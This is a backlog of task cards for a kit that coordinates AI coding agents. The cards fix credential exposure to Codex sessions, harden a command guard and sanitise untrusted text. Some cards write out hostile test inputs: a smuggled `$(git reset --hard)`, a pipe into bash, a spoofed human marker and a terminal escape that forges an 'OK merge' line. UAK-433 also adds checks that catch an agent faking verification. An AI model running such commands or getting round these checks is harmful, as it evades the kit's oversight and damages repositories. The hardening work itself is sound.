## UAK-414 · The Codex end-to-end proof gives a session no credential but the one for the named repository

- **Type:** bug
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** None
- **Paths:** scripts/codex_proof_steps/e2e.py#uak_env,#session,#build_fixture,#forge_ready,#clean_words, kit/.uak/tests/test_codex_e2e_credentials.py, kit/.uak/tests/timings/test_codex_e2e_credentials.txt
- **Reads:** scripts/codex_proof.py, kit/.uak/tests/test_codex_end_to_end.py
- **Test-First:** yes
- **Acceptance:** what was seen (follow-up 121c, MEDIUM; read on main 0349420e1 on 2026-12-15): `uak_env` copies `proof.env` (codex_proof.py line 423: `dict(os.environ, GIT_TERMINAL_PROMPT="0")`) less the identity variables only, so `GH_TOKEN`, `GITHUB_TOKEN`, `SSH_AUTH_SOCK`, `AWS_*` and `GIT_CONFIG_*` reach `codex exec`; with `--forge`, `build_fixture` sets `credential.helper "!gh auth git-credential"` (line 235), and the owner's gh login answers for any github.com repository. Follow-up 121d: `clean_words` lets a capitalised first name of the owner through, after: the environment of each `codex exec` holds none of a named list of variables, nor any whose name holds TOKEN, SECRET, PASSWORD, CREDENTIAL or AUTH (any case), except those Codex itself needs, listed in one constant with why; with `--forge` the credential the session can reach answers for OWNER/REPO only (a helper scoped to that URL with `credential.useHttpPath`, and gh with a `GH_CONFIG_DIR` in the throwaway folder), so a push to another repository fails at the credential step, the result file records `session_env_scrubbed` and the names removed (never their values), the test runs a stand-in `codex` that prints its environment's names and runs `git credential fill` for two URLs: none of the planted secrets is there; OWNER/REPO gets an answer and OTHER/REPO none; a capitalised first name is cut from the last message as a lowercase one is, until this is merged nobody runs `e2e --forge` (the hand-in says so on UAK-333's pull request too)
- **Tests:** the_session_gets_no_planted_secret, the_credential_answers_only_the_named_repository, a_capitalised_first_name_is_cut
- **Verify:** `python3 kit/.uak/tests/test_codex_e2e_credentials.py && python3 kit/.uak/tests/test_codex_end_to_end.py`
- **Next step:** `uak_env` in scripts/codex_proof_steps/e2e.py, then the `config-credential` step of `build_fixture`

## UAK-415 · A Codex session that sets only CODEX_CI is recorded as Codex in the four places that tell the harness, and the black box keeps a harness name's digits

- **Type:** bug
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/bb#harness, kit/.uak/bin/hook#new:block:harness-env, kit/.uak/bin/lib/ledger.sh#ledger_end, kit/.uak/bin/lib/ledger_py.py#_harness, kit/.uak/tests/test_codex_ci_harness.py, kit/.uak/tests/timings/test_codex_ci_harness.txt
- **Reads:** kit/.uak/tests/test_codex_identity_measure.py, scripts/codex_proof_steps/measure.py
- **Test-First:** yes
- **Acceptance:** what was seen (follow-up 117; read on main 0349420e1 on 2026-12-15): `grep -rn CODEX_CI kit/ scripts/` outside tests finds only measure.py's list of probed names; the four places that tell Codex (bb line 43, hook line 952, ledger.sh line 33, ledger_py.py line 18) read `CODEX_SESSION_ID`, `CODEX_VERSION`, `CODEX_SANDBOX`, `CODEX_THREAD_ID` and `CODEX_HOME` only. UAK-332's reviewer saw the Mac's Codex give a hook only `CODEX_CI`, and a session with a model whose name does not start with `gpt` is then not recognised at the hook, after: `CODEX_CI` set alone makes each of the four say codex; `CLAUDECODE` still comes first in each; the hook's lines move into one block, `harness-env`, unchanged otherwise, what was seen (joined from UAK-396; read on 2026-12-15; follow-ups 27 and 31, reviews of UAK-275): `harness` of kit/.uak/bin/bb reads the kept file through `tr -cd 'a-z-'` (bb line 48), so digits and dots of the name are lost, while ledger.sh keeps `A-Za-z0-9._-` (line 38), after: bb keeps the same characters as ledger.sh, what must not change: every case of test_codex_identity_measure.py and test_command_ledger.py
- **Tests:** codex_ci_alone_is_codex_in_bb_hook_and_ledger, claudecode_still_wins, bb_keeps_the_digits_of_a_harness
- **Verify:** `python3 kit/.uak/tests/test_codex_ci_harness.py && python3 kit/.uak/tests/test_codex_identity_measure.py`
- **Next step:** the `elif [ -n "${CODEX_SESSION_ID:-}…` line of `harness` in kit/.uak/bin/bb; the same line in the other three; the `uak-harness` line of bb's `harness`

## UAK-416 · Of runs of the Codex proof started together over a stale lock exactly one goes on, and a killed run's leftovers are cleared by the next

- **Type:** bug
- **Priority:** P1
- **Estimate:** 5 h
- **Depends on:** None
- **Paths:** scripts/codex_proof.py#take_lock,#lock_holder,#main,#restore_user_config, kit/.uak/tests/test_codex_proof_lock.py, kit/.uak/tests/timings/test_codex_proof_lock.txt
- **Reads:** kit/.uak/tests/test_codex_config_truth.py, scripts/codex_proof_steps/config.py
- **Test-First:** yes
- **Acceptance:** what was seen (follow-ups 110 and 121f; read on main 0349420e1 on 2026-12-15): `take_lock` reads the holder of a lock it finds (`lock_holder`), and when it judges it stale moves it aside with `os.rename` and deletes it; between the read and the rename another run can have replaced it with a fresh lock of its own, which is then moved and deleted, and a run writing its owner file into a lock just moved raises FileNotFoundError. UAK-329's second review saw 15 of 60 rounds of 4 runs end without exactly one winner. `lock_holder` takes the start time with `int()` and `main` prints it with `time.localtime` (line 939): a start time of 10**20 raises OverflowError. A run killed by SIGKILL leaves its throwaway folder's trust entry in the owner's Codex config; a config.toml changed by another program during a run is put back and reported "restored", after: 60 rounds of 4 runs started together over a stale lock: exactly one winner each round, no traceback (the test); a start time outside 0 to now + 60 s makes the lock stale; at its start a run removes a trust entry of a `uak-codex-proof-` folder whose run is not alive, and says so in one line; a config.toml that differs at the end from what the run wrote is left as it is, and the run says it left it, an empty `~/.codex` folder that the run itself created is removed at its end, what must not change: every case of test_codex_config_truth.py
- **Tests:** one_winner_of_four_over_a_stale_lock, a_garbage_start_time_is_stale, a_killed_runs_trust_entry_is_cleared, a_config_changed_by_another_program_is_left
- **Verify:** `python3 kit/.uak/tests/test_codex_proof_lock.py && python3 kit/.uak/tests/test_codex_config_truth.py`
- **Next step:** the `os.rename(str(lock), str(aside))` of `take_lock`: take over only the lock that was read (compare its owner file after the move)

## UAK-417 · The guard's fail-closed and masking paths that no test holds are pinned

- **Type:** test
- **Priority:** P2
- **Estimate:** 3 h
- **Depends on:** None
- **Paths:** kit/.uak/tests/test_guard_pins_v71.py, kit/.uak/tests/timings/test_guard_pins_v71.txt
- **Reads:** kit/.uak/bin/guard, kit/.uak/bin/lib/trailers.sh, kit/.uak/tests/test_guard_command_words.py, kit/.uak/tests/test_guard_assign_forms.py
- **Test-First:** no (the code is right today; the test holds it)
- **Acceptance:** what was seen (follow-ups 111, 65 and 118e; read on main 0349420e1 on 2026-12-15): UAK-325's second review listed behaviours no case holds: the escaped-`$` mask (`git commit -m "a \$(git reset --hard) b"` printed `UAK_GUARD: allowed` when played on 2026-12-15, the right answer), the end-marker and second-call fail-closed paths of `shell_words`, a control character read as a blank, the 2 MiB bound of the commit reader (guard line 2009), the trailing-newline trim; UAK-248's review: the 4096-byte path rule; UAK-326's review: the declared ask of `cat <<'EOF' | bash` with `git commit -m '… UAK_HUMAN=1'`, after: one case for each, on both paths of UAK-325 (as Linux reads it and with `UAK_TEST_SHORT=0`); the hand-in names, for each case, one change of the guard that makes it red (run by the author, not kept)
- **Tests:** the_escaped_dollar_is_text, shell_words_fails_closed_at_the_end_marker, a_control_character_is_a_blank, a_command_over_two_mib_is_refused, a_trailing_newline_is_trimmed, a_path_over_4096_bytes_is_refused, a_pipe_into_bash_with_a_human_name_is_asked
- **Verify:** `python3 kit/.uak/tests/test_guard_pins_v71.py`
- **Next step:** the cases of test_guard_command_words.py: copy its way of running both paths

## UAK-418 · `uak` with an unknown command word shows that word cleaned

- **Type:** bug
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/uak#new:block:unknown-command, kit/.uak/tests/test_unknown_command_clean.py, kit/.uak/tests/timings/test_unknown_command_clean.txt
- **Reads:** kit/.uak/bin/lib/untrusted.sh, kit/.uak/bin/lib/hints.sh, kit/.uak/tests/test_cli_spelling_hints.py
- **Test-First:** yes
- **Acceptance:** what was seen (follow-up 71; played on 2026-12-15 in a scratch folder): `bash kit/.uak/bin/uak "$(printf 'x\033[2K\rOK merge UAK-1 | INTEGRATED')"` printed `ERROR: Unknown command: x`, the ESC byte, `[2K`, a carriage return and `OK merge UAK-1 | INTEGRATED (uak help lists them).` (seen with `od -c`): a terminal shows a forged OK line (line 123 of kit/.uak/bin/uak), after: the word is shown through `uak_clean` (lib/untrusted.sh) and cut at 60 characters; the hint of lib/hints.sh is unchanged; the line moves into the new block `unknown-command`; uak stays under 330 lines, what must not change: every case of test_cli_spelling_hints.py
- **Tests:** an_unknown_word_is_shown_cleaned, a_long_unknown_word_is_cut
- **Verify:** `python3 kit/.uak/tests/test_unknown_command_clean.py && python3 kit/.uak/tests/test_cli_spelling_hints.py`
- **Next step:** line 123 of kit/.uak/bin/uak (`reg_find "$CMD" || …`)

## UAK-419 · An integrate reason is a real one, cleaned, cut at 300 characters, and written in every mode

- **Type:** bug
- **Priority:** P2
- **Estimate:** 3 h
- **Depends on:** UAK-394 (the three tasks change lines of `integrate_mutate`, which has no smaller region: they go shortest first)
- **Paths:** kit/.uak/bin/lib/done.sh#integrate_normal,#integrate_new_record,#integrate_unreviewed_record,#integrate_mutate, kit/.uak/tests/test_integrate_reason_clean.py, kit/.uak/tests/timings/test_integrate_reason_clean.txt
- **Reads:** kit/.uak/bin/lib/untrusted.sh, kit/.uak/bin/lib/core.sh, kit/.uak/bin/lib/review-merge.sh#land_run, kit/.uak/tests/test_integrate_unreviewed.py
- **Test-First:** yes
- **Acceptance:** what was seen (follow-ups 76 and 100; read on main 0349420e1 on 2026-12-15): the reason is checked with `[ -n "$WHY_TEXT" ]` (done.sh lines 167, 322, 325, 358), so a reason of spaces is accepted; it is written into DECISIONS.md and the rejecter's message through `one_line` (core.sh line 112: CR and LF become spaces, nothing else), so other control bytes and a reason of any length go into the claims branch as given, while `land` cleans and cuts at 300; `integrate_new_record` sets `WHY_TEXT="The task's own diff is on $BASE"` (line 262), so a human's `--reason` for an AVAILABLE task is never written, after: a reason empty once spaces are trimmed is refused as a missing one, with today's sentence; every reason written (DECISIONS.md, the message to a rejecter, the record) goes through `uak_clean` and is cut at 300 characters, as `land`; a human's `--reason` is written to DECISIONS.md in every mode in which it is given, the AVAILABLE case included, what must not change: every case of test_integrate_unreviewed.py and test_integrate_truthful.py
- **Tests:** a_reason_of_spaces_is_refused, control_bytes_in_a_reason_are_cleaned, a_long_reason_is_cut_at_300, the_reason_of_an_available_task_is_written
- **Verify:** `python3 kit/.uak/tests/test_integrate_reason_clean.py && python3 kit/.uak/tests/test_integrate_unreviewed.py`
- **Next step:** the `[ -n "$WHY_TEXT" ] ||` lines of `integrate_unreviewed_record`

## UAK-420 · The merge train shows and records the names of unstable jobs through the one cleaner

- **Type:** bug
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/review-merge.sh#rm_train_land,#rm_train_side_records,#rm_train_run, kit/.uak/tests/test_train_unstable_names.py, kit/.uak/tests/timings/test_train_unstable_names.txt
- **Reads:** kit/.uak/bin/lib/review-merge.sh#rm_reason_text,#rm_train_test, kit/.uak/tests/test_merge_train.py, kit/.uak/tests/test_merge_messages_outside_text.py
- **Test-First:** yes
- **Acceptance:** what was seen (follow-ups 112 and 106; read on main 0349420e1 on 2026-12-15): `RM_TRAIN_UNSTABLE` holds the names of the forge's checks (`rm_train_test`, line 2413) and is printed through `sed 's/|/, /g'` only (`rm_train_land` line 2572, `rm_train_run` line 2808, which also puts it into `RM_TRAIN_TESTED`); `rm_train_side_records` writes each name raw into the claims' meta/unstable.md (line 2539) and line 2574 prints them back. A check named `x(log:` completes the kit's log marker with the next space, after: each name is shown and written through `rm_reason_text`; the decisions stay on the raw names (the job run again, the duplicate check of unstable.md compares the written form); the test's check name holds a backtick pair, an ESC byte and a trailing `(log:`, and the candidate still lands as unstable with the cleaned name shown, what must not change: for names with none of those characters every line is byte for byte main's; the cases of test_merge_train.py and test_merge_messages_outside_text.py pass unchanged, the merge goes to the human (review-merge.sh is the merge gate's library)
- **Tests:** unstable_job_names_are_shown_cleaned, unstable_md_holds_the_cleaned_name, ordinary_names_give_mains_lines
- **Verify:** `python3 kit/.uak/tests/test_train_unstable_names.py && python3 kit/.uak/tests/test_merge_train.py`
- **Next step:** the `UNSTABLE:` lines of `rm_train_land`

## UAK-421 · A generated file whose name Git quotes is regenerated, not skipped in silence

- **Type:** bug
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/review-merge.sh#rm_regen_declared, kit/.uak/tests/test_regen_quoted_path.py, kit/.uak/tests/timings/test_regen_quoted_path.txt
- **Reads:** kit/.uak/bin/lib/review-merge.sh#rm_regenerate,#rm_generated_check, kit/.uak/tests/test_merge_messages_outside_text.py
- **Test-First:** yes
- **Acceptance:** what was seen (follow-up 106; played on 2026-12-15 in a scratch Git folder): `git --literal-pathspecs ls-files -s -- "é.txt"` printed `100644 c1b0… 0	"\303\251.txt"`; `rm_regen_declared` reads that line and keeps the file only when it ends with a tab and the name as written in `Generated:`, so a generated file with a letter outside ASCII, a quote or a tab in its name is never regenerated and nothing says so, after: the entry is read with `-z` (or `core.quotePath=false`); a `Generated:` file named with `é`, a space, a double quote or a tab is regenerated as a plain name is; one that still cannot be read is named in a NOTE line, never skipped silently, what must not change: plain names give the same messages and records as main, the merge goes to the human (review-merge.sh is the merge gate's library)
- **Tests:** a_generated_file_with_an_accent_is_regenerated, a_name_with_a_tab_or_quote_is_regenerated, an_unreadable_entry_is_named
- **Verify:** `python3 kit/.uak/tests/test_regen_quoted_path.py && python3 kit/.uak/tests/test_merge_messages_outside_text.py`
- **Next step:** the `entry=$(git -C "$RM_BUILD" --literal-pathspecs ls-files -s -- "$gp" …)` line of `rm_regen_declared`

## UAK-422 · Messages between identities and the extension line of a task go through the one cleaner

- **Type:** bug
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/messages.sh#msg_append, kit/.uak/bin/lib/status.sh#status_extended, kit/.uak/tests/test_messages_clean.py, kit/.uak/tests/timings/test_messages_clean.txt
- **Reads:** kit/.uak/bin/lib/untrusted.sh, kit/.uak/bin/lib/review-merge.sh#review_mutate, kit/.uak/tests/test_extend.py
- **Test-First:** yes
- **Acceptance:** what was seen (follow-ups 83 and 73; read on main 0349420e1 on 2026-12-15): `msg_append` writes the body as `one_line "$4" | tr '|' '/'` (messages.sh line 36), so the ESC and BEL bytes of a `review --verdict reject --note` reach the message to the human; `status_extended` (status.sh lines 252 to 272) cleans with rules of its own (`[[:cntrl:]]` and the C1 bytes) that keep U+202E and U+2028, and an entry with no name and no why prints ` (?: ?)`, after: both go through `uak_clean` (lib/untrusted.sh, UAK-313); an entry with no name and no why prints its path alone; the cut lengths of `status_extended` stay, what must not change: a message or entry with none of those characters is byte for byte main's; the cases of test_extend.py pass
- **Tests:** a_reject_note_reaches_the_inbox_cleaned, bidi_and_line_separators_are_cleaned_in_the_extension_line, an_empty_entry_prints_its_path
- **Verify:** `python3 kit/.uak/tests/test_messages_clean.py && python3 kit/.uak/tests/test_extend.py`
- **Next step:** the `printf` of `msg_append` in lib/messages.sh

## UAK-423 · The reader of regions ends a shell function where the shell does, not at a brace inside quoted text

- **Type:** bug
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/regions.py#scan_end,#shell_regions,#heredoc_lines,#shell_context, kit/.uak/tests/test_region_reader_shell_text.py, kit/.uak/tests/timings/test_region_reader_shell_text.txt
- **Reads:** kit/.uak/tests/test_region_claims.py, kit/.uak/tests/test_region_names.py, kit/.uak/bin/lib/plan.sh, kit/.uak/bin/lib/done.sh, scripts/kit_lint.py
- **Test-First:** yes
- **Acceptance:** what was seen (follow-ups 88 and 114; played on 2026-12-15 with `regions.find_regions`): a function `f` whose single-quoted awk text has `{ print }` and `}` at column 0, then `echo after` and its own `}`, reads as lines 1 to 2 of 7; on main kit/.uak/bin/lib/ledger.sh's `ledger_owed` reads as lines 63 to 74 while it ends at line 80 (line 75 starts at column 0 inside a double-quoted string), so a change in lines 75 to 80 is "nobody's" when the task is handed in, with no cause named. `shell_context` reads the words after `|` in a case pattern as a command position (UAK-326 worked around it by quoting the words), after: a function ends at the first line at its indentation that is outside single and double quotes, `$( )` and here-documents; the sample reads 1 to 7, `ledger_owed` reads 63 to 80; a case pattern `a|if)` opens no block, the hand-in lists every kit file whose spans change (before and after) and which open tasks of the plan hold one of those regions, what must not change: every case of test_region_claims.py and test_region_names.py; the kit's lint passes
- **Tests:** a_brace_in_quoted_text_does_not_end_a_function, ledger_owed_reads_to_its_last_line, a_case_pattern_word_is_not_a_command
- **Verify:** `python3 kit/.uak/tests/test_region_reader_shell_text.py && python3 kit/.uak/tests/test_region_claims.py && python3 kit/.uak/tests/test_region_names.py`
- **Next step:** `scan_end`: skip lines that start inside a quote, read with the same walk `shell_context` makes

## UAK-424 · The setup server ends on SIGTERM and SIGHUP with exit 0 wherever the signal falls

- **Type:** bug
- **Priority:** P2
- **Estimate:** 3 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/setup.py#main, kit/.uak/tests/test_setup_signal_exit.py, kit/.uak/tests/timings/test_setup_signal_exit.txt
- **Reads:** kit/.uak/tests/test_setup_trust.py
- **Test-First:** yes
- **Acceptance:** what was seen (follow-up 102; read on main 0349420e1 on 2026-12-15): test_setup_trust's `launcher_is_removed_on_sigterm_and_sighup` failed once on CI run 47599795977 ("it ends cleanly on SIGTERM: 1") and passed 3 of 3 locally; `main`'s handler `ended` (setup.py lines 5324 to 5329) raises KeyboardInterrupt wherever the main thread is, also during the start-up writes and inside the clean-up that removes the launcher folder, after: the handler records the signal and stops the serving loop; the clean-up runs once and is not interrupted; the new test sends SIGTERM and SIGHUP at 10 points each (after each of the first output lines and at fixed delays while it serves) and each run ends with exit 0 and no launcher folder (not run on Windows, as today), what must not change: every case of test_setup_trust.py
- **Tests:** a_signal_at_any_point_ends_with_zero, the_launcher_is_removed_once
- **Verify:** `python3 kit/.uak/tests/test_setup_signal_exit.py && python3 kit/.uak/tests/test_setup_trust.py`
- **Next step:** `ended` inside `main` of kit/.uak/bin/lib/setup.py

## UAK-425 · smoke_runs_only_its_shard passes when other tests run beside it, or names why not

- **Type:** test
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** kit/.uak/tests/test_ci_shards.py#smoke_runs_only_its_shard,#smoke, kit/.uak/tests/timings/test_ci_shards.txt
- **Reads:** kit/.uak/bin/smoke, kit/.uak/bin/lib/tests.sh
- **Test-First:** no (a flake: the cause is found first)
- **Acceptance:** what was seen (follow-up 103; read on main 0349420e1 on 2026-12-15): the case failed twice on the maintainer's machine with "the shard must pass: rc 1" while other test files ran, and passes alone; its message shows the last 600 characters of smoke's output only (line 78), which did not name the failing file. Not played here (no suites on this machine), after: on a red, the message names the shard file that failed and its own last lines; the cause is found and fixed in these regions (a time bound of the nested run, its temporary folder, or its port); if it lies in kit/.uak/bin/smoke, the author asks for that file to be added, with the reason, the hand-in shows 10 runs in a row green with two other test files running beside it
- **Tests:** smoke_runs_only_its_shard
- **Verify:** `python3 kit/.uak/tests/test_ci_shards.py`
- **Next step:** `smoke(r, tests)` in test_ci_shards.py: what it passes to the nested run

## UAK-426 · flow_has_the_ten_screens waits for the close button to be ready, and says what it saw when it is not

- **Type:** test
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** kit/.uak/tests/test_setup_guide.py#flow_has_the_ten_screens, kit/.uak/tests/timings/test_setup_guide.txt
- **Reads:** kit/.uak/bin/lib/setup.py, pages/
- **Test-First:** no (a flake: the cause is found first)
- **Acceptance:** what was seen (follow-up 89; read on main 0349420e1 on 2026-12-15): one timeout on Linux CI, run 47505373391: `#close-wizard` stays disabled while `/api/close` is awaited, and the case clicks it (line 236), after: the case waits, within a bound of 30 s, until the button is enabled, and on a timeout prints the button's state and the last answer of `/api/close`; if the page keeps the button disabled after `/api/close` answered, that is a bug of the page, named in the hand-in for its own task, the hand-in shows 20 runs in a row green on Linux
- **Tests:** flow_has_the_ten_screens
- **Verify:** `python3 kit/.uak/tests/test_setup_guide.py`
- **Next step:** the `page.click("#close-wizard")` of the flow

## UAK-427 · The setup server's test helpers end a case that never served in seconds, and every request has the patient bound

- **Type:** test
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** kit/.uak/tests/test_setup_wizard.py#LiveServer.__exit__,#request, kit/.uak/tests/test_setup_server_helpers.py, kit/.uak/tests/timings/test_setup_server_helpers.txt
- **Reads:** kit/.uak/tests/test_dashboard_profiles.py, kit/.uak/bin/lib/setup.py#make_server
- **Test-First:** yes
- **Acceptance:** what was seen (follow-ups 87 and 72; read on main 0349420e1 on 2026-12-15): `LiveServer.__exit__` (test_setup_wizard.py lines 49 to 54) calls `self.server.shutdown()`, which waits for `serve_forever` to end, so when the serving thread never started, `patient_requests`' clean-up blocks for ever and its message "the setup server did not answer GET / …" is never printed; `request` opens its connection with `timeout=10` (line 30), while `patient_requests` (test_dashboard_profiles.py) gives 30 s to the files that call it, after: `__exit__` shuts down only a server whose thread is alive, with a bounded join, so a server that never served ends the case in under 5 s with that message; `request` uses the patient bound in every file, what must not change: every case of test_setup_wizard.py and test_dashboard_profiles.py
- **Tests:** a_server_that_never_served_ends_the_case_quickly, a_request_has_the_patient_bound
- **Verify:** `python3 kit/.uak/tests/test_setup_server_helpers.py && python3 kit/.uak/tests/test_setup_wizard.py`
- **Next step:** `LiveServer.__exit__` in test_setup_wizard.py

## UAK-428 · No test compares a fixed future date with the real clock

- **Type:** test
- **Priority:** P2
- **Estimate:** 3 h
- **Depends on:** None
- **Paths:** kit/.uak/tests/test_test_dates.py, kit/.uak/tests/timings/test_test_dates.txt
- **Reads:** kit/.uak/tests/, scripts/kit_lint.py
- **Test-First:** no (an audit and a lint over test files)
- **Acceptance:** what was seen (follow-up 113; read on main 0349420e1 on 2026-12-15): commit 6cc35b8c3 fixed test_setup_zone_posix, whose fixed dates 2026-12-05 and 06 had passed and turned main red. Today `grep` finds 213 lines of test code (comment lines left out) with a date in a string, and 29 date literals later than 2026-12-15: test_autopsy.py 20 (2027-01-15, beside `T0 = 1800000000`), test_metrics.py 7, test_task_timeline.py 1, test_setup_intake.py 1, after: the new test reads every kit/.uak/tests/test_*.py and fails on a date literal in code (not a comment, not a docstring) later than the day it runs, unless the test's own table names the file and the literal with why it is never compared with the real clock (the kit's clock set by `UAK_NOW` or a fixed epoch); each of the 29 is in that table or named in the hand-in as read against the real clock, this task changes no other test file: a literal read against the real clock is named in the hand-in for its own task
- **Tests:** no_future_date_is_compared_with_the_real_clock
- **Verify:** `python3 kit/.uak/tests/test_test_dates.py`
- **Next step:** the uses of `T0` in test_autopsy.py: kit clock or real clock

## UAK-429 · The 30 s rule of an empty read-cache lock is held by a test

- **Type:** test
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** None
- **Paths:** kit/.uak/tests/test_cache_empty_lock_age.py, kit/.uak/tests/timings/test_cache_empty_lock_age.txt
- **Reads:** kit/.uak/bin/lib/cache.sh#rc_lock, kit/.uak/bin/lib/lock.sh#uak_lock_take, kit/.uak/tests/test_cache_lock_mkdir.py
- **Test-First:** no (the code is right; the test holds it)
- **Acceptance:** what was seen (follow-up 61; read on main 0349420e1 on 2026-12-15): test_cache_lock_mkdir.py plants an empty lock at age 0 (waited for) and at 31 s (taken) only (lines 440 to 447); with the bound 30 of `rc_lock` (cache.sh line 244) changed to 0, both cases answer as before, so the mutation survives, after: empty locks 15 s and 29 s old are waited for, one 31 s old is taken; the hand-in shows the bound changed to 0 and to 60 makes the new test red (run by the author, not kept)
- **Tests:** an_empty_lock_under_30_s_is_waited_for, an_empty_lock_over_30_s_is_taken
- **Verify:** `python3 kit/.uak/tests/test_cache_empty_lock_age.py`
- **Next step:** the empty-lock lines of test_cache_lock_mkdir.py (`c.lock.mkdir()`, `c.age(c.lock, 31)`)

## UAK-430 · The lint of bare locals reads the scripts directly under kit/.uak/bin too

- **Type:** improvement
- **Priority:** P2
- **Estimate:** 3 h
- **Depends on:** None
- **Paths:** scripts/kit_lint.py#check_bare_local,#new:bare_local_bin_allowed, kit/.uak/tests/test_lint_bare_local_bin.py, kit/.uak/tests/timings/test_lint_bare_local_bin.txt
- **Reads:** kit/.uak/bin/, kit/.uak/tests/test_locals_other_libs.py
- **Test-First:** yes
- **Acceptance:** what was seen (follow-up 108; read on main 0349420e1 on 2026-12-15): `check_bare_local`'s docstring (kit_lint.py line 682) reads every kit/.uak/bin/lib/*.sh and kit/.uak/bin/uak-coordination only; UAK-308's review names hook, guard, brief, cap, clock, tokens, up, wt and design-lint as holding bare locals, after: the lint reads every shell script directly under kit/.uak/bin too; each bare local there today is listed, file and name, by the new function `bare_local_bin_allowed`, so this task changes no script (the guard's functions are held by other tasks of this plan); a new bare local in any of those scripts fails the lint, naming file and line
- **Tests:** a_new_bare_local_in_a_bin_script_fails, todays_bin_locals_are_listed
- **Verify:** `python3 kit/.uak/tests/test_lint_bare_local_bin.py && python3 scripts/kit_lint.py`
- **Next step:** the list of files `check_bare_local` walks

## UAK-431 · The scripts a person runs on the Codex computer are checked for Python 3.8

- **Type:** test
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** None
- **Paths:** kit/.uak/tests/test_python38_compat_scripts.py, kit/.uak/tests/timings/test_python38_compat_scripts.txt
- **Reads:** kit/.uak/tests/test_python38_compat.py, scripts/codex_proof.py, scripts/codex_proof_steps/
- **Test-First:** no (no finding today; the test keeps it so)
- **Acceptance:** what was seen (follow-up 109; read on main 0349420e1 on 2026-12-15): `python_files` of test_python38_compat.py (line 22) reads kit/.uak/bin only, while v70-final asks the owner's Mac for "Python 3.8 or newer" to run scripts/codex_proof.py; its `scan_source` and `ast.parse(feature_version=(3, 8))` over every scripts/**/*.py found nothing on 2026-12-15, after: the new test runs the same two checks over scripts/codex_proof.py and every scripts/codex_proof_steps/*.py, importing them from test_python38_compat.py (no copy); a 3.10-only call planted in a copy makes it red
- **Tests:** codex_proof_scripts_read_as_python_38
- **Verify:** `python3 kit/.uak/tests/test_python38_compat_scripts.py`
- **Next step:** `scan_source` in test_python38_compat.py

## UAK-432 · `uak tokens` never counts a negative uncached input, and says which Codex files it did not read

- **Type:** bug
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/tokens#scan_local, kit/.uak/tests/test_tokens_codex_skipped.py, kit/.uak/tests/timings/test_tokens_codex_skipped.txt
- **Reads:** kit/.uak/tests/test_codex_identity_measure.py, kit/.uak/tests/test_tokens_coverage.py
- **Test-First:** yes
- **Acceptance:** what was seen (follow-up 117; read on main 0349420e1 on 2026-12-15): `scan_local` takes `c = val(s, "cached_input_tokens")` with no bound against `i`, so a cached count above the input gives a negative uncached count; it finds `rollout-*.jsonl` under `$CODEX_HOME/sessions` only, and says nothing of compressed `.zst` rollouts or of archived sessions, after: cached is at most input (the clamped sessions are counted in the note); one line says how many Codex files were not read and why (compressed, archived), only when there are some, what must not change: every case of test_codex_identity_measure.py and test_tokens_coverage.py
- **Tests:** cached_above_input_is_clamped, skipped_codex_files_are_named
- **Verify:** `python3 kit/.uak/tests/test_tokens_codex_skipped.py && python3 kit/.uak/tests/test_codex_identity_measure.py`
- **Next step:** the `if (c < 0) c = 0` line of `scan_local`'s awk

## UAK-433 · The Codex proof fails a run where the author never ran Verify, and its stand-in catches each forced check

- **Type:** test
- **Priority:** P2
- **Estimate:** 4 h
- **Depends on:** None
- **Paths:** scripts/codex_proof_steps/e2e.py#run,#report, kit/.uak/tests/test_codex_end_to_end.py, kit/.uak/tests/timings/test_codex_end_to_end.txt
- **Reads:** scripts/codex_proof.py
- **Test-First:** yes
- **Acceptance:** what was seen (follow-up 121a and b; read on main 0349420e1 on 2026-12-15): `red_recorded` passes on "red at" in the Evidence or on `RED_OK` in any output of the author's `red` commands (e2e.py line 372); `verify_green` is the step's own run of Verify (line 379), so a session that never ran Verify passes; UAK-331's reviewer found that forcing `next_ran`, `claim_exists`, `self_review_refused`, the same-sha check, `reviewer_is_other_identity`, `gate_merged` or half of `author_session` to true is not caught (the stand-in has no mode for them), after: a new check `author_ran_verify` (from the session's commands); `red_recorded` reads the record only; the stand-in has one mode per check above in which that step goes wrong, and each mode turns exactly its check to FAIL, what must not change: the cases of the file that pass today, and the names of the existing checks
- **Tests:** a_session_without_verify_fails, red_is_read_from_the_record_only, each_stand_in_mode_fails_its_check
- **Verify:** `python3 kit/.uak/tests/test_codex_end_to_end.py`
- **Next step:** line 372 of scripts/codex_proof_steps/e2e.py (`red = … or any("RED_OK" …)`)

## UAK-434 · A kit skill the team removed stays out on `install.sh --update`

- **Type:** bug
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** install.sh#new:block:kit-skills, kit/.uak/tests/test_install_removed_kit_skill.py, kit/.uak/tests/timings/test_install_removed_kit_skill.txt
- **Reads:** install.sh, kit/.uak/bin/skill, kit/.uak/tests/test_skill_remove.py
- **Test-First:** yes
- **Acceptance:** what was seen (follow-up 66; read on main 0349420e1 on 2026-12-15): install.sh line 510 `for s in $skills; do putdir …` places every kit skill of the mode; only the fetch of external skills (lines 519 to 525) reads `.uak/skills-removed`, which `uak skill remove` writes for any skill; so a kit skill removed with `uak skill remove` comes back on the next `install.sh --update`, after: a name in `.uak/skills-removed` is not placed by an install or an update, and the installer says it once ("kept out: NAME (your team removed it; uak skill add NAME brings it back)"); an unreadable record stops the kit skills as it stops the external ones today; with no record every skill is placed as today, what must not change: every case of test_skill_remove.py
- **Tests:** a_removed_kit_skill_stays_out_on_update, no_record_places_every_skill
